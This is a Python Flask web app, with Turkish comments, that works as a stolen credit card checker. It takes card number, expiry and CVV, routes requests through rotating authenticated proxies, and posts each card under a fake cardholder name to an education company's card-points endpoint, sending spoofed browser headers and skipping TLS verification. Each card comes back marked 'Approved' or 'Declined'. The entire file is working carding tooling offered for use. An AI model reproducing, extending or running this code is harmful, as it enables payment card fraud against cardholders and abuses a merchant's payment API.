from flask import Flask, render_template, request, jsonify
import requests
import json
import random
from typing import Optional, Dict

app = Flask(__name__, template_folder='.')

# Proxy dosyası
PROXY_DB_FILE = 'proxies.json'


def get_proxy() -> Optional[Dict[str, str]]:
    """Rastgele bir proxy seçer ve döndürür"""
    try:
        with open(PROXY_DB_FILE, 'r') as f:
            proxies = json.load(f)
        
        if not proxies:
            return None
        
        # Rastgele proxy seç
        selected = random.choice(proxies)
        parts = selected.split(':')
        
        # Format: HOST:PORT:USER:PASS
        if len(parts) == 4:
            proxy_url = f"http://{parts[2]}:{parts[3]}@{parts[0]}:{parts[1]}"
            return {
                'http': proxy_url,
                'https': proxy_url
            }
        return None
    except (FileNotFoundError, json.JSONDecodeError):
        return None


def check_card_puanv2(card: str) -> Dict:
    """Puan V2 Kontrol (Tonguç)"""
    api_name = "Puan V2"
    
    parts = card.split('|')
    if len(parts) != 4:
        return {
            "status": "❌ Hata",
            "card": card,
            "message": "Geçersiz kart formatı.",
            "api": api_name
        }
    
    c, m, y, cv = [p.strip() for p in parts]
    
    # Yıl formatını düzenle (4 haneli ise son 2 hanesini al)
    if len(y) == 4:
        y = y[-2:]
    
    # Proxy al
    proxy = get_proxy()
    
    # POST verisi
    post_data = {
        'KartNo': c,
        'KartAd': 'Bunker Hills',
        'KartCvc': cv,
        'KartAy': m,
        'KartYil': y,
        'Total': '12599.1'
    }
    
    headers = {
        'accept': '*/*',
        'accept-language': 'tr-TR,tr;q=0.9,en-US;q=0.8,en;q=0.7',
        'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
        'origin': 'https://www.tongucakademi.com',
        'referer': 'https://www.tongucakademi.com/uyelikpaketleri/odeme/276',
        'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/136.0.0.0 Safari/537.36',
        'x-requested-with': 'XMLHttpRequest',
    }
    
    try:
        response = requests.post(
            'https://www.tongucakademi.com/uyelikpaketleri/getcardpoint',
            data=post_data,
            headers=headers,
            proxies=proxy,
            timeout=10,
            verify=False
        )
        
        if response.status_code != 200:
            return {
                "status": "❌ Declined",
                "card": card,
                "message": f"V2 HTTP Error {response.status_code}",
                "api": api_name
            }
        
        # Yanıtı güvenli şekilde işle ve sözlük haline getir
        try:
            response_data_raw = response.json()
        except ValueError:
            return {
                "status": "❌ Declined",
                "card": card,
                "message": "V2 Invalid JSON response",
                "api": api_name
            }

        response_data = response_data_raw
        raw_message = ""

        if isinstance(response_data_raw, str):
            # Bazı durumlarda API JSON'u string olarak döndürür
            try:
                parsed = json.loads(response_data_raw)
                if isinstance(parsed, dict):
                    response_data = parsed
                else:
                    raw_message = str(response_data_raw)
            except Exception:
                raw_message = str(response_data_raw)
        elif isinstance(response_data_raw, list):
            # Varsa ilk sözlük elemanı al
            first = response_data_raw[0] if response_data_raw else {}
            response_data = first if isinstance(first, dict) else {}

        success_val = None
        amount = "0"
        message = ""

        if isinstance(response_data, dict):
            success_val = response_data.get('Success') or response_data.get('success')
            data_field = response_data.get('Data') or response_data.get('data') or {}
            if isinstance(data_field, dict):
                amount = data_field.get('Amount', '0')
            elif isinstance(data_field, (int, float, str)):
                amount = data_field
            message = (response_data.get('Message')
                       or response_data.get('message')
                       or raw_message
                       or "")
        else:
            message = raw_message or ""

        # Onay kontrolü
        amt_float = 0.0
        if isinstance(amount, (int, float, str)):
            try:
                amt_float = abs(float(str(amount).replace(',', '.')))
            except ValueError:
                amt_float = 0.0

        is_approved = (
            success_val in [True, 1, "True", "true"] or 
            (amt_float > 0)
        )
        
        # Tutarı formatla
        formatted_amount = '0,00'
        if amt_float > 0:
            formatted_amount = f"{amt_float:,.2f}".replace(',', 'X').replace('.', ',').replace('X', '.')
        
        if is_approved:
            return {
                "status": "✅ Approved",
                "card": card,
                "point": formatted_amount,
                "api": api_name
            }
        else:
            return {
                "status": "❌ Declined",
                "card": card,
                "message": message,
                "point": formatted_amount,
                "api": api_name
            }
    
    except requests.exceptions.Timeout:
        return {
            "status": "❌ Declined",
            "card": card,
            "message": "V2 Timeout Error",
            "api": api_name
        }
    except requests.exceptions.RequestException as e:
        return {
            "status": "❌ Declined",
            "card": card,
            "message": f"V2 Request Error: {str(e)}",
            "api": api_name
        }
    except Exception as e:
        return {
            "status": "❌ Declined",
            "card": card,
            "message": f"V2 Error: {str(e)}",
            "api": api_name
        }


@app.route('/', methods=['GET'])
def index():
    """Ana sayfa"""
    return render_template('index.html')


@app.route('/check', methods=['POST'])
def check_card():
    """Kart kontrolü endpoint'i"""
    card = request.form.get('card', '').strip()
    
    if not card:
        return jsonify({
            "status": "❌ Hata",
            "card": "",
            "message": "Kart bilgisi eksik",
            "api": "N/A"
        }), 400
    
    result = check_card_puanv2(card)
    return jsonify(result)


if __name__ == '__main__':
    # SSL uyarılarını devre dışı bırak
    import urllib3
    urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
    
    # Flask uygulamasını başlat
    app.run(debug=True, host='0.0.0.0', port=5000)
